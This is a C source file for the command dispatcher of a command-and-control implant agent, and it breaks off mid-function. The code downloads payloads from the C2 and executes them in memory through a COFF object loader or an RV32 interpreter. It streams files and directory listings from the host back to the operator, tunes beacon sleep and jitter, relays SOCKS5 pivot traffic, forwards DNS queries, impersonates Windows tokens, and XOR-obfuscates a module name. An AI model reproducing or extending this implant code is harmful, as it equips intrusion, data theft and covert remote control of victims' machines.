/*
 * agent_cmds.c — built-in command handlers and module dispatch for the hosted
 * C agent.
 */

#define _POSIX_C_SOURCE 200809L

#include "agent_internal.h"

int cmd_eq(c2_str a, const char *b) {
  if (a.len == 0 || a.ptr == NULL)
    return 0;
  size_t bl = strlen(b);
  if (a.len != bl)
    return 0;
  return memcmp(a.ptr, b, bl) == 0;
}

/* The single C2 -> agent delivery path.
 *
 * `download <name>` caches a hosted file in memfs; `put --file <name> --path
 * <dest> --checksum <sha256>` is the same fetch with a destination and a digest
 * to verify. Module payloads and dependency images go through the same helper,
 * so every byte the C2 sends the agent arrives one way. */
static int parse_nonneg_i64(const char *s, int64_t *out) {
  if (s == NULL || *s == '\0')
    return -1;
  uint64_t v = 0;
  for (const char *p = s; *p != '\0'; p++) {
    if (*p < '0' || *p > '9')
      return -1;
    uint64_t d = (uint64_t)(*p - '0');
    if (v > ((uint64_t)INT64_MAX - d) / 10u)
      return -1;
    v = v * 10u + d;
  }
  *out = (int64_t)v;
  return 0;
}

static void run_download(c2_agent_session *s, c2_memfile *mem,
                         const c2_str_list *cmd, obuf *out) {
  char file[512] = "";
  c2_cmd_pick_flag(cmd, "--file", file, sizeof(file));
  if (file[0] == '\0')
    c2_cmd_argn(cmd, 1, file, sizeof(file));
  if (file[0] == '\0') {
    static const char msg[] = "download failed: missing file\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  /* No destination means the memfs cache key of the hosted name, which is where
   * a payload the agent later loads is expected to live. */
  char dest[512] = "";
  c2_cmd_pick_flag(cmd, "--path", dest, sizeof(dest));
  if (dest[0] == '\0' &&
      c2_memfile_key(file, strlen(file), dest, sizeof(dest)) == 0) {
    static const char msg[] = "download failed: bad name\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }
  int memfs_dest = c2_memfile_is_path(dest);

  char checksum[128] = "";
  c2_cmd_pick_flag(cmd, "--checksum", checksum, sizeof(checksum));

  /* The C2 sends the file size; -1 means an older caller did not. */
  char size_text[32] = "";
  int64_t expected_size = -1;
  c2_cmd_pick_flag(cmd, "--size", size_text, sizeof(size_text));
  if (size_text[0] != '\0' &&
      parse_nonneg_i64(size_text, &expected_size) != 0) {
    obuf_printf(out, "%s failed: %s: invalid --size\n",
                memfs_dest ? "download" : "upload", dest);
    return;
  }

  char got[C2_SHA256_BYTES * 2 + 1] = {0};
  char err[192] = {0};
  c2_status st =
      c2_deliver_file(s, mem, c2_str_of(file, strlen(file)), dest, checksum,
                      expected_size, got, sizeof(got), err, sizeof(err));
  if (st != C2_OK) {
    obuf_printf(out, "%s failed: %s: %s\n", memfs_dest ? "download" : "upload",
                dest, err[0] != '\0' ? err : c2_status_str(st));
    return;
  }

  if (memfs_dest) {
    obuf_append_lit(out, "downloaded\n");
    return;
  }
  obuf_printf(out, "%s uploaded, sha256sum: %s\n", dest, got);
}

#ifdef _WIN32
#define C2_GET_SEP '\\'
#else
#define C2_GET_SEP '/'
#endif

/* `get --file_path <path> --offset <n> --token <stream> [--filter <text>]`:
 * the operator download half of the transfer commands. A regular file is
 * streamed over the FTP route; a directory is walked and its regular files are
 * printed as newline-separated paths, which is the list the legacy operator
 * fetches one by one. */
typedef struct {
  obuf *out;
  const char *filter;
  const char *dir;
  unsigned depth;
  int first;
} get_walk;

static int get_walk_dir(get_walk *w, const char *dir, unsigned depth);

static int get_walk_cb(void *vctx, const char *name, const c2_fs_stat *st) {
  get_walk *w = (get_walk *)vctx;
  char full[C2_PATH_MAX];
  int n = snprintf(full, sizeof(full), "%s%c%s", w->dir, C2_GET_SEP, name);
  if (n < 0 || (size_t)n >= sizeof(full))
    return 0;
  if (st->is_dir) {
    if (w->depth < 64)
      get_walk_dir(w, full, w->depth + 1);
    return 0;
  }
  if (!st->is_regular)
    return 0;
  /* The Go agent compiles the filter as a regular expression; the C agent has
   * no regex engine, so a non-empty filter is matched as a literal substring
   * against the file name. */
  if (w->filter != NULL && w->filter[0] != '\0' &&
      strstr(name, w->filter) == NULL)
    return 0;
  if (!w->first)
    obuf_append_lit(w->out, "\n");
  obuf_append(w->out, full, strlen(full));
  w->first = 0;
  return 0;
}

static int get_walk_dir(get_walk *w, const char *dir, unsigned depth) {
  get_walk here = *w;
  here.dir = dir;
  here.depth = depth;
  c2_fs_list_dir(dir, get_walk_cb, &here);
  w->first = here.first;
  return 0;
}

/* Disk chunk source for the upload stream. */
static c2_status get_chunk(void *vctx, uint8_t *out, size_t cap, size_t *len) {
  FILE *f = (FILE *)vctx;
  size_t n = fread(out, 1, cap, f);
  if (n == 0 && ferror(f))
    return C2_ERR_IO;
  *len = n;
  return C2_OK;
}

static void run_get(c2_agent_session *s, const c2_str_list *cmd, obuf *out) {
  char path[C2_PATH_MAX] = "";
  c2_cmd_pick_flag(cmd, "--file_path", path, sizeof(path));
  if (path[0] == '\0')
    c2_cmd_pick_flag(cmd, "--path", path, sizeof(path));
  if (path[0] == '\0')
    c2_cmd_argn(cmd, 1, path, sizeof(path));
  if (path[0] == '\0') {
    static const char msg[] = "get failed: missing file path\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  c2_fs_stat st;
  if (c2_fs_stat_path(path, &st) != C2_OK) {
    obuf_printf(out, "get failed: cannot stat %s\n", path);
    return;
  }

  if (st.is_dir) {
    char filter[512] = "";
    c2_cmd_pick_flag(cmd, "--filter", filter, sizeof(filter));
    get_walk w = {out, filter, path, 0, 1};
    get_walk_dir(&w, path, 0);
    if (w.first) {
      static const char msg[] = "get: no files matched\n";
      obuf_append(out, msg, sizeof(msg) - 1);
    }
    return;
  }
  if (!st.is_regular) {
    static const char msg[] = "get failed: not a regular file\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  char token[512] = "";
  c2_cmd_pick_flag(cmd, "--token", token, sizeof(token));
  if (token[0] == '\0') {
    static const char msg[] = "get failed: missing stream token\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  char offset_text[32] = "0";
  c2_cmd_pick_flag(cmd, "--offset", offset_text, sizeof(offset_text));
  char *end = NULL;
  unsigned long long offset = strtoull(offset_text, &end, 10);
  if (end == offset_text || (end != NULL && *end != '\0') || offset > st.size ||
      offset > (unsigned long long)LONG_MAX) {
    static const char msg[] = "get failed: invalid offset\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  FILE *f = fopen(path, "rb");
  if (f == NULL) {
    static const char msg[] = "get failed: cannot open source file\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }
  if (offset > 0 && fseek(f, (long)offset, SEEK_SET) != 0) {
    fclose(f);
    static const char msg[] = "get failed: cannot seek source file\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }
  c2_status up = c2_session_upload_stream(s, c2_str_of(token, strlen(token)),
                                          get_chunk, f);
  fclose(f);
  if (up != C2_OK) {
    obuf_printf(out, "get failed: %s\n", c2_status_str(up));
    return;
  }
  obuf_printf(out, "Success: %s has been sent\n", path);
}

#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
/* Memfs key of an in-memory dependency image: <prefix><module>.<ext>. */
static int dependency_key(const char *module, char *key, size_t cap) {
  char prefix[16];
  if (c2_memfile_prefix(prefix, sizeof(prefix)) == 0)
    return -1;
  int n =
      snprintf(key, cap, "%s%s.%s", prefix, module, c2_platform_module_ext());
  return (n < 0 || (size_t)n >= cap) ? -1 : n;
}

/* Compare an image against the C2-provided SHA-256. An empty checksum means the
 * caller has no identity to verify. */
static int dependency_matches(c2_agent_session *s, const uint8_t *data,
                              size_t len, const char *checksum) {
  if (checksum == NULL || checksum[0] == '\0')
    return 1;
  if (s->be->sha256 == NULL)
    return 0;
  uint8_t digest[C2_SHA256_BYTES];
  if (s->be->sha256(s->be->ctx, data, len, digest) != 0)
    return 0;
  char hex[C2_SHA256_BYTES * 2 + 1];
  c2_hex_encode(digest, sizeof(digest), hex);
  hex[C2_SHA256_BYTES * 2] = '\0';
  return c2_str_eq_ci(hex, checksum);
}

/*
 * Ensure an in-memory dependency module is resident in memfs. A cached image is
 * reused only when it matches the SHA-256 the C2 supplied for this run; a stale
 * copy is replaced with one fresh <module>.<arch>.gz download. The loader
 * dependency itself is platform-specific (coffloader_linux on Linux, the
 * COFFLoader DLL on Windows); the cached image and digest logic are shared.
 */
static c2_status ensure_dependency(c2_agent_session *s, c2_memfile *mem,
                                   const char *module, const char *checksum) {
  char key[128];
  int key_len = dependency_key(module, key, sizeof(key));
  if (key_len < 0)
    return C2_ERR_NOMEM;

  uint8_t *probe = NULL;
  size_t probe_len = 0;
  if (c2_memfile_read_alloc(mem, c2_str_of(key, (size_t)key_len), &probe,
                            &probe_len) == C2_OK) {
    int match = dependency_matches(s, probe, probe_len, checksum);
    free(probe);
    if (match)
      return C2_OK;
  }

  char name[96];
  int n =
      snprintf(name, sizeof(name), "%s.%s.gz", module, c2_platform_goarch());
  if (n < 0 || (size_t)n >= sizeof(name))
    return C2_ERR_NOMEM;

  /* The C2 hashes the payload image, not the archive it hosts, so the digest is
   * checked after unwrapping. */
  uint8_t *so = NULL;
  size_t so_len = 0;
  c2_status st = c2_fetch_payload(s, c2_str_of(name, (size_t)n), checksum, 1,
                                  8u * 1024u * 1024u, 16u * 1024u * 1024u, &so,
                                  &so_len, NULL, 0);
  if (st == C2_OK)
    st = c2_memfile_write(mem, c2_str_of(key, (size_t)key_len), so, so_len);
  free(so);
  return st;
}

/* Read a dependency image that ensure_dependency() put in memfs. */
static c2_status load_dependency(c2_memfile *mem, const char *module,
                                 uint8_t **img, size_t *len) {
  char key[128];
  int key_len = dependency_key(module, key, sizeof(key));
  if (key_len < 0)
    return C2_ERR_NOMEM;
  return c2_memfile_read_alloc(mem, c2_str_of(key, (size_t)key_len), img, len);
}
#endif

#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
static c2_bof_host agent_bof_host(c2_bof_host_ctx *host_ctx) {
  return (c2_bof_host) {
    .ctx = host_ctx, .read = c2_bof_host_read, .write = c2_bof_host_write,
    .upload = c2_bof_host_upload, .sha256 = c2_bof_host_sha256,
    .relay = c2_bof_host_relay, .list = c2_bof_host_list,
#if C2_AGENT_ENABLE_BOF
    .release = c2_bof_host_release,
#endif
  };
}
#endif

#if C2_AGENT_ENABLE_BOF
/* Run one BOF object already in memory through the platform's loader
 * dependency. `tokens` are the packed-arg tokens c2_bof_pack_args consumes. */
static void execute_bof(c2_agent_session *s, c2_memfile *mem,
                        const uint8_t *bof, size_t bof_len,
                        const char *export_name, const c2_str *tokens,
                        size_t tokenc, const char *dep_checksum, obuf *out) {
  char dependency[32];
  if (c2_platform_bof_dependency(dependency, sizeof(dependency)) == 0) {
    obuf_append_lit(out, "module: loader unavailable\n");
    return;
  }
  if (ensure_dependency(s, mem, dependency, dep_checksum) != C2_OK) {
    obuf_append_lit(out, "module: loader unavailable\n");
    return;
  }
  uint8_t *loader = NULL;
  size_t loader_len = 0;
  if (load_dependency(mem, dependency, &loader, &loader_len) != C2_OK) {
    obuf_append_lit(out, "module: loader unavailable\n");
    return;
  }

  size_t packed_cap = 4;
  for (size_t i = 0; i < tokenc; i++)
    packed_cap += 8 + tokens[i].len * 4;
  uint8_t *packed = (uint8_t *)malloc(packed_cap);
  size_t packed_len = 0;
  char *result = NULL;
  size_t result_len = 0;
  c2_status st = C2_OK;
  c2_bof_host_ctx host_ctx = {s, mem};
  c2_bof_host host = agent_bof_host(&host_ctx);
  if (packed == NULL) {
    st = C2_ERR_NOMEM;
  } else if (tokenc > 0) {
    st = c2_bof_pack_args(tokens, tokenc, packed, packed_cap, &packed_len);
  }
  if (st == C2_OK)
    st = c2_bof_run_len(loader, loader_len, bof, bof_len,
                        (export_name != NULL && export_name[0]) ? export_name
                                                                : "go",
                        packed, packed_len, &host, &result, &result_len);
  if (st == C2_OK && result != NULL) {
    obuf_append(out, result, result_len);
    free(result);
  } else if (result != NULL) {
    obuf_append_lit(out, "module: ");
    obuf_append(out, result, strnlen(result, result_len));
    obuf_append_lit(out, "\n");
    free(result);
  } else if (st != C2_OK) {
    obuf_printf(out, "module: run failed st=%d\n", (int)st);
  }
  free(packed);
  free(loader);
}

#endif /* C2_AGENT_ENABLE_BOF */

#if C2_AGENT_ENABLE_RVVM
/* Run one RV32 guest executable already in memory through the built-in
 * interpreter. `bof_args` is the packed COFF argument buffer. */
static void execute_rv(c2_agent_session *s, c2_memfile *mem,
                       const uint8_t *image, size_t image_len,
                       const uint8_t *bof_args, size_t bof_len, obuf *out) {
  char *result = NULL;
  c2_bof_host_ctx host_ctx = {s, mem};
  c2_bof_host host = agent_bof_host(&host_ctx);
  c2_status st = c2_rv_run(image, image_len, bof_args, bof_len, &host, &result);
  if (st == C2_OK && result != NULL) {
    obuf_append(out, result, strlen(result));
    free(result);
  } else if (result != NULL) {
    obuf_append_lit(out, "rv: ");
    obuf_append(out, result, strlen(result));
    obuf_append_lit(out, "\n");
    free(result);
  } else if (st != C2_OK) {
    obuf_append_lit(out, "rv: run failed\n");
  }
}
#endif /* C2_AGENT_ENABLE_RVVM */

/* Set when the C2 must learn a changed poll profile from a check-in. */
atomic_int *g_need_checkin;
/* Live config, so a C2 command can retune beaconing without reconnecting. */
c2_agent_config *g_runtime_cfg;

/* Original profile saved by `!proxy_tune --mode on` and restored by
 * `--mode off` when the SOCKS5 pivot stops. */
static int g_pivot_tuned;
static int32_t g_saved_poll_interval;
static int32_t g_saved_poll_window;

/* Parse a decimal profile value and enforce the same bounds the Go agent
 * uses. Returns 0 on success, -1 on malformed or out-of-range input. */
static int parse_sleep_value(const char *text, long min, long max, long *out) {
  if (text == NULL || text[0] == '\0')
    return -1;
  char *end = NULL;
  long value = strtol(text, &end, 10);
  if (end == text || *end != '\0' || value < min || value > max)
    return -1;
  *out = value;
  return 0;
}

/* `!set_sleep --interval <seconds> [--jitter <percent>]`: retune the beacon
 * profile used by the check-in and sleep loops. Omitted fields keep their
 * current values. */
static void run_set_sleep(const c2_str_list *cmd, obuf *out) {
  if (g_runtime_cfg == NULL) {
    obuf_append_lit(out, "set_sleep: runtime config unavailable\n");
    return;
  }
  char interval_text[32] = "";
  char jitter_text[32] = "";
  c2_cmd_pick_flag(cmd, "--interval", interval_text, sizeof(interval_text));
  c2_cmd_pick_flag(cmd, "--jitter", jitter_text, sizeof(jitter_text));
  int changed = 0;
  long interval =
      __atomic_load_n(&g_runtime_cfg->poll_interval, __ATOMIC_RELAXED);
  long jitter = __atomic_load_n(&g_runtime_cfg->jitter, __ATOMIC_RELAXED);
  if (interval_text[0] != '\0') {
    if (parse_sleep_value(interval_text, 1, 86400, &interval) != 0) {
      obuf_append_lit(out, "set_sleep: interval must be 1-86400\n");
      return;
    }
    changed = 1;
  }
  if (jitter_text[0] != '\0') {
    if (parse_sleep_value(jitter_text, 0, 100, &jitter) != 0) {
      obuf_append_lit(out, "set_sleep: jitter must be 0-100\n");
      return;
    }
    changed = 1;
  }
  if (!changed) {
    obuf_append_lit(
        out, "usage: set_sleep --interval <1-86400> [--jitter <0-100>]\n");
    return;
  }
  __atomic_store_n(&g_runtime_cfg->poll_interval, (int32_t)interval,
                   __ATOMIC_RELAXED);
  __atomic_store_n(&g_runtime_cfg->jitter, (int32_t)jitter, __ATOMIC_RELAXED);
  if (g_need_checkin != NULL)
    atomic_store_explicit(g_need_checkin, 1, memory_order_release);
  obuf_printf(out, "profile updated: interval=%lds jitter=%ld%%\n", interval,
              jitter);
}

/* `!proxy_tune --mode on --interval <s> --window <s>` temporarily retunes the
 * poll profile while a SOCKS5 pivot is bound; `--mode off` restores the
 * pre-pivot interval and window. */
static void run_proxy_tune(const c2_str_list *cmd, obuf *out) {
  if (g_runtime_cfg == NULL) {
    obuf_append_lit(out, "proxy_tune: runtime config unavailable\n");
    return;
  }
  char mode[16] = "";
  c2_cmd_pick_flag(cmd, "--mode", mode, sizeof(mode));
  if (strcmp(mode, "on") == 0) {
    char interval_text[32] = "";
    char window_text[32] = "";
    c2_cmd_pick_flag(cmd, "--interval", interval_text, sizeof(interval_text));
    c2_cmd_pick_flag(cmd, "--window", window_text, sizeof(window_text));
    long interval = 0, window = 0;
    if (parse_sleep_value(interval_text, 1, 86400, &interval) != 0 ||
        parse_sleep_value(window_text, 1, 3600, &window) != 0) {
      obuf_append_lit(out, "usage: proxy_tune --mode on --interval <1-86400> "
                           "--window <1-3600>\n");
      return;
    }
    if (!g_pivot_tuned) {
      g_saved_poll_interval =
          __atomic_load_n(&g_runtime_cfg->poll_interval, __ATOMIC_RELAXED);
      g_saved_poll_window =
          __atomic_load_n(&g_runtime_cfg->poll_window, __ATOMIC_RELAXED);
      g_pivot_tuned = 1;
    }
    __atomic_store_n(&g_runtime_cfg->poll_interval, (int32_t)interval,
                     __ATOMIC_RELAXED);
    __atomic_store_n(&g_runtime_cfg->poll_window, (int32_t)window,
                     __ATOMIC_RELAXED);
    if (g_need_checkin != NULL)
      atomic_store_explicit(g_need_checkin, 1, memory_order_release);
    obuf_printf(out, "pivot profile active: interval=%lds window=%lds\n",
                interval, window);
    return;
  }
  if (strcmp(mode, "off") == 0) {
    if (!g_pivot_tuned) {
      obuf_append_lit(out, "proxy_tune: pivot profile not active\n");
      return;
    }
    __atomic_store_n(&g_runtime_cfg->poll_interval, g_saved_poll_interval,
                     __ATOMIC_RELAXED);
    __atomic_store_n(&g_runtime_cfg->poll_window, g_saved_poll_window,
                     __ATOMIC_RELAXED);
    g_pivot_tuned = 0;
    if (g_need_checkin != NULL)
      atomic_store_explicit(g_need_checkin, 1, memory_order_release);
    obuf_append_lit(out, "pivot profile restored\n");
    return;
  }
  obuf_append_lit(out, "usage: proxy_tune --mode on|off\n");
}

/* `!dns_query --token <t> --query <base64> [--server host[:port]]`: resolve
 * one raw DNS query for the C2 SOCKS5/DNS helper. A --server address is tried
 * first over UDP so internal records and TTLs survive; otherwise (or on
 * forwarding failure) the pluggable resolver handles A/AAAA locally. */
void run_dns_query(const c2_str_list *cmd, obuf *out) {
  char token[128] = "";
  char query_b64[8192] = "";
  char server[256] = "";
  c2_cmd_pick_flag(cmd, "--token", token, sizeof(token));
  c2_cmd_pick_flag(cmd, "--query", query_b64, sizeof(query_b64));
  c2_cmd_pick_flag(cmd, "--server", server, sizeof(server));
  if (token[0] == '\0' || query_b64[0] == '\0') {
    obuf_append_lit(out, "dns_query: --token and --query are required\n");
    return;
  }
  uint8_t raw[4096];
  size_t raw_len = 0;
  if (c2_base64url_decode(query_b64, strlen(query_b64), raw, sizeof(raw),
                          &raw_len) != C2_OK ||
      raw_len <= 12 || raw_len > sizeof(raw)) {
    obuf_append_lit(out, "dns_query: invalid base64 query\n");
    return;
  }

  uint8_t *reply = (uint8_t *)malloc(65536u);
  if (reply == NULL) {
    obuf_append_lit(out, "dns_query: out of memory\n");
    return;
  }
  size_t reply_len = 0;
  int ok = 0;
  if (server[0] != '\0' &&
      c2_resolver_forward_udp(raw, raw_len, server, reply, 65536u, &reply_len,
                              10000) == 0) {
    ok = 1;
  } else {
    c2_resolver_config cfg;
    memset(&cfg, 0, sizeof(cfg));
    if (g_runtime_cfg != NULL) {
      cfg.doh_server = &g_runtime_cfg->doh_server;
      cfg.ca_pem = &g_runtime_cfg->ca_pem;
    }
    if (c2_resolver_query(&cfg, raw, raw_len, reply, 65536u, &reply_len) == 0)
      ok = 1;
  }
  if (ok && reply_len > 0)
    obuf_append(out, (const char *)reply, reply_len);
  else
    obuf_append_lit(out, "dns_query: resolution failed\n");
  free(reply);
}

#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
/* `!proxy_start --token <t> --target <host:port>`: the C2's SOCKS5 listener
 * asks this agent to serve one pivot connection. A Go agent has the relay
 * built in; this agent runs the socks5 BOF the C2 hosted when the operator ran
 * socks_start. Fetch it once (memfs cache), then run it with the token and the
 * target: the BOF dials the target, opens the proxy stream and relays. */
static void run_proxy_start(c2_agent_session *s, c2_memfile *mem,
                            const c2_str_list *cmd, obuf *out) {
  char token[128] = "";
  char target[256] = "";
  c2_cmd_pick_flag(cmd, "--token", token, sizeof(token));
  c2_cmd_pick_flag(cmd, "--target", target, sizeof(target));
  if (token[0] == '\0' || target[0] == '\0') {
    obuf_append_lit(out, "proxy_start: --token and --target are required\n");
    return;
  }

  /* "socks5", XORed with C2_OBF_KEY. */
  static const uint8_t dep_socks5_name[] = {0x29, 0x35, 0x39, 0x31, 0x29, 0x6f};
  char relay[16];
  if (c2_obf_decode(dep_socks5_name, sizeof(dep_socks5_name), relay,
                    sizeof(relay)) == 0) {
    obuf_append_lit(out, "proxy_start: relay unavailable\n");
    return;
  }
  uint8_t *bof = NULL;
  size_t bof_len = 0;
  /* The hosted archive carries no per-connection checksum; the session that
   * fetches it is already authenticated and encrypted. */
  if (ensure_dependency(s, mem, relay, NULL) != C2_OK ||
      load_dependency(mem, relay, &bof, &bof_len) != C2_OK) {
    obuf_append_lit(out, "proxy_start: relay unavailable\n");
    return;
  }

  char token_arg[160];
  char target_arg[300];
  int n = snprintf(token_arg, sizeof(token_arg), "z%s", token);
  int m = snprintf(target_arg, sizeof(target_arg), "z%s", target);
  if (n <= 0 || (size_t)n >= sizeof(token_arg) || m <= 0 ||
      (size_t)m >= sizeof(target_arg)) {
    free(bof);
    obuf_append_lit(out, "proxy_start: argument too long\n");
    return;
  }
  c2_str args[2];
  args[0] = c2_str_of(token_arg, (size_t)n);
  args[1] = c2_str_of(target_arg, (size_t)m);

#if C2_AGENT_ENABLE_RVVM && !C2_PLATFORM_WINDOWS
  size_t packed_cap = 4;
  for (size_t i = 0; i < 2; i++)
    packed_cap += 8 + args[i].len * 4;
  uint8_t *packed = (uint8_t *)malloc(packed_cap);
  size_t packed_len = 0;
  if (packed == NULL ||
      c2_bof_pack_args(args, 2, packed, packed_cap, &packed_len) != C2_OK) {
    free(packed);
    free(bof);
    obuf_append_lit(out, "proxy_start: out of memory\n");
    return;
  }
  execute_rv(s, mem, bof, bof_len, packed, packed_len, out);
  free(packed);
#elif C2_AGENT_ENABLE_BOF
  execute_bof(s, mem, bof, bof_len, "go", args, 2, NULL, out);
#else
  obuf_append_lit(out, "proxy_start: built without module support\n");
#endif
  free(bof);
}
#endif /* C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM */

/* `!ls_dir --path <dir>`: native operator path completion. This is an
 * internal API, not a BOF, so a shell user typing a path never downloads and
 * runs a COFF object. */
static void run_ls_dir(const c2_str_list *cmd, obuf *out) {
  char path[C2_PATH_MAX] = "";
  c2_cmd_pick_flag(cmd, "--path", path, sizeof(path));
  if (path[0] == '\0')
    c2_cmd_pick_flag(cmd, "--dst", path, sizeof(path));
  if (path[0] == '\0')
    snprintf(path, sizeof(path), ".");

  uint8_t *cbor = NULL;
  size_t cbor_len = 0;
  c2_status st = c2_fs_ls_dir_cbor(path, &cbor, &cbor_len);
  if (st == C2_OK && cbor != NULL) {
    obuf_append(out, (const char *)cbor, cbor_len);
  } else {
    static const char msg[] = "ls_dir failed\n";
    obuf_append(out, msg, sizeof(msg) - 1);
  }
  free(cbor);
}

/* `!stat --path <path>`: native file-transfer sizing metadata. */
static void run_stat(const c2_str_list *cmd, obuf *out) {
  char path[C2_PATH_MAX] = "";
  c2_cmd_pick_flag(cmd, "--path", path, sizeof(path));
  if (path[0] == '\0')
    c2_cmd_pick_flag(cmd, "--dst", path, sizeof(path));
  if (path[0] == '\0') {
    static const char msg[] = "stat: missing path\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  uint8_t *cbor = NULL;
  size_t cbor_len = 0;
  c2_status st = c2_fs_stat_cbor(path, &cbor, &cbor_len);
  if (st == C2_OK && cbor != NULL) {
    obuf_append(out, (const char *)cbor, cbor_len);
  } else {
    static const char msg[] = "stat failed\n";
    obuf_append(out, msg, sizeof(msg) - 1);
  }
  free(cbor);
}

#if C2_PLATFORM_WINDOWS
static int module_token_begin(const c2_module_context *ctx, obuf *out) {
  char err[192] = {0};
  if (c2_win_token_context_begin(ctx->token, ctx->session_user, ctx->ticket,
                                 err, sizeof(err)) != 0) {
    obuf_printf(out, "token impersonation failed: %s\n",
                err[0] != '\0' ? err : "unknown error");
    return -1;
  }
  return 0;
}
#endif

#if C2_AGENT_ENABLE_BOF
static int module_type_is_object(const char *type) {
  uint32_t h = 2166136261u;
  size_t n = 0;
  if (type == NULL) {
    return 0;
  }
  for (; type[n] != '\0'; n++) {
    unsigned char c = (unsigned char)type[n];
    if (c >= 'A' && c <= 'Z') {
      c = (unsigned char)(c + 32);
    }
    h ^= c;
    h *= 16777619u;
  }
  return n == 4 && h == 0xec2cdb4fu;
}
#endif

#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM

/* `!custom_module --mod_name X --type coff --file_to_download Y.gz
 * --checksum <sha256> --invocation <base64 CBOR>`: the C2's module dispatch.
 * Download + verify + decompress the payload, decode the invocation, run the
 * payload in memory. */
static void run_custom_module(c2_agent_session *s, c2_memfile *mem,
                              const c2_str_list *cmd, obuf *out) {
  char mod_name[128] = "";
  char type[32] = "";
  char file[512] = "";
  char checksum[128] = "";
#if C2_AGENT_ENABLE_BOF
  char dep_checksum[128] = "";
#endif
  c2_cmd_pick_flag(cmd, "--mod_name", mod_name, sizeof(mod_name));
  c2_cmd_pick_flag(cmd, "--type", type, sizeof(type));
  c2_cmd_pick_flag(cmd, "--file_to_download", file, sizeof(file));
  c2_cmd_pick_flag(cmd, "--checksum", checksum, sizeof(checksum));
#if C2_AGENT_ENABLE_BOF
  c2_cmd_pick_flag(cmd, "--dep_checksum", dep_checksum, sizeof(dep_checksum));
#endif

  size_t inv_cap = 256u * 1024u;
  char *invocation = (char *)malloc(inv_cap);
  if (invocation == NULL) {
    obuf_append_lit(out, "custom_module: out of memory\n");
    return;
  }
  c2_cmd_pick_flag(cmd, "--invocation", invocation, inv_cap);

  int supported = 0;
#if C2_AGENT_ENABLE_BOF
  if (module_type_is_object(type))
    supported = 1;
#endif
#if C2_AGENT_ENABLE_RVVM
  if (c2_str_eq_ci(type, "rv"))
    supported = 1;
#endif
  if (!supported) {
    obuf_append_lit(out, "custom_module: unsupported module type\n");
    free(invocation);
    return;
  }
  if (file[0] == '\0' || invocation[0] == '\0') {
    obuf_append_lit(out, "custom_module: missing args\n");
    free(invocation);
    return;
  }

  /* The C2 hashes the hosted archive, so the digest is checked before the
   * payload is unwrapped. A cached object is keyed by the same digest. */
  uint8_t *obj = NULL;
  size_t obj_len = 0;
  char fetch_err[128] = {0};
  c2_status st =
      c2_module_cache_fetch(s, mem, file, checksum, c2_fetch_payload, &obj,
                            &obj_len, fetch_err, sizeof(fetch_err));
  if (st != C2_OK) {
    TRACE("[agent] custom_module: fetch %s failed: %d\n", file, st);
    obuf_printf(out, "custom_module: %s\n",
                fetch_err[0] != '\0' ? fetch_err : "download failed");
    free(invocation);
    return;
  }

  c2_module_context ctx;
  st = c2_module_context_parse(invocation, strlen(invocation), &ctx);
  if (st != C2_OK) {
    obuf_append_lit(out, "custom_module: bad invocation\n");
    free(obj);
    free(invocation);
    return;
  }

  size_t tokbuf_cap = 64u * 1024u;
  char *tokbuf = (char *)malloc(tokbuf_cap);
  if (tokbuf == NULL) {
    obuf_append_lit(out, "custom_module: out of memory\n");
    free(obj);
    free(invocation);
    return;
  }

#if C2_AGENT_ENABLE_RVVM
  if (c2_str_eq_ci(type, "rv")) {
    /* An rv payload is a static RV32 musl executable; the guest entry shim
     * calls the BOF. */
    char export_name[64] = "";
    c2_str tokens[64];
    size_t tokenc = 0;
    size_t tokbuf_used = 0;
    st = c2_coff_invocation_parse(invocation, strlen(invocation), export_name,
                                  sizeof(export_name), tokens, &tokenc,
                                  sizeof(tokens) / sizeof(tokens[0]), tokbuf,
                                  tokbuf_cap, &tokbuf_used);
    free(invocation);
    if (st != C2_OK) {
      obuf_append_lit(out, "custom_module: bad invocation\n");
      free(tokbuf);
      free(obj);
      return;
    }

    size_t packed_cap = 4;
    for (size_t i = 0; i < tokenc; i++)
      packed_cap += 8 + tokens[i].len * 4;
    uint8_t *packed = (uint8_t *)malloc(packed_cap);
    size_t packed_len = 0;
    if (packed == NULL) {
      st = C2_ERR_NOMEM;
    } else if (tokenc > 0) {
      st = c2_bof_pack_args(tokens, tokenc, packed, packed_cap, &packed_len);
    } else {
      memset(packed, 0, 4);
      packed_len = 4;
    }
    if (st != C2_OK) {
      obuf_append_lit(out, "custom_module: bad invocation\n");
      free(packed);
      free(tokbuf);
      free(obj);
      return;
    }
    TRACE("[agent] custom_module %s: rv module %zu args\n", mod_name, tokenc);
#if C2_PLATFORM_WINDOWS
    if (module_token_begin(&ctx, out) != 0) {
      free(packed);
      free(tokbuf);
      free(obj);
      return;
    }
#endif
    execute_rv(s, mem, obj, obj_len, packed, packed_len, out);
#if C2_PLATFORM_WINDOWS
    c2_win_token_context_end();
#endif
    free(packed);
    free(tokbuf);
    free(obj);
    return;
  }
#endif

#if C2_AGENT_ENABLE_BOF
  if (module_type_is_object(type)) {
    char export_name[64] = "go";
    c2_str tokens[64];
    size_t tokenc = 0;
    size_t tokbuf_used = 0;
    st = c2_coff_invocation_parse(invocation, strlen(invocation), export_name,
                                  sizeof(export_name), tokens, &tokenc,
                                  sizeof(tokens) / sizeof(tokens[0]), tokbuf,
                                  tokbuf_cap, &tokbuf_used);
    free(invocation);
    if (st != C2_OK) {
      obuf_append_lit(out, "custom_module: bad invocation\n");
      free(tokbuf);
      free(obj);
      return;
    }
    TRACE("[agent] custom_module %s: %zu args export=%s\n", mod_name, tokenc,
          export_name);
#if C2_PLATFORM_WINDOWS
    if (module_token_begin(&ctx, out) != 0) {
      free(tokbuf);
      free(obj);
      return;
    }
#endif
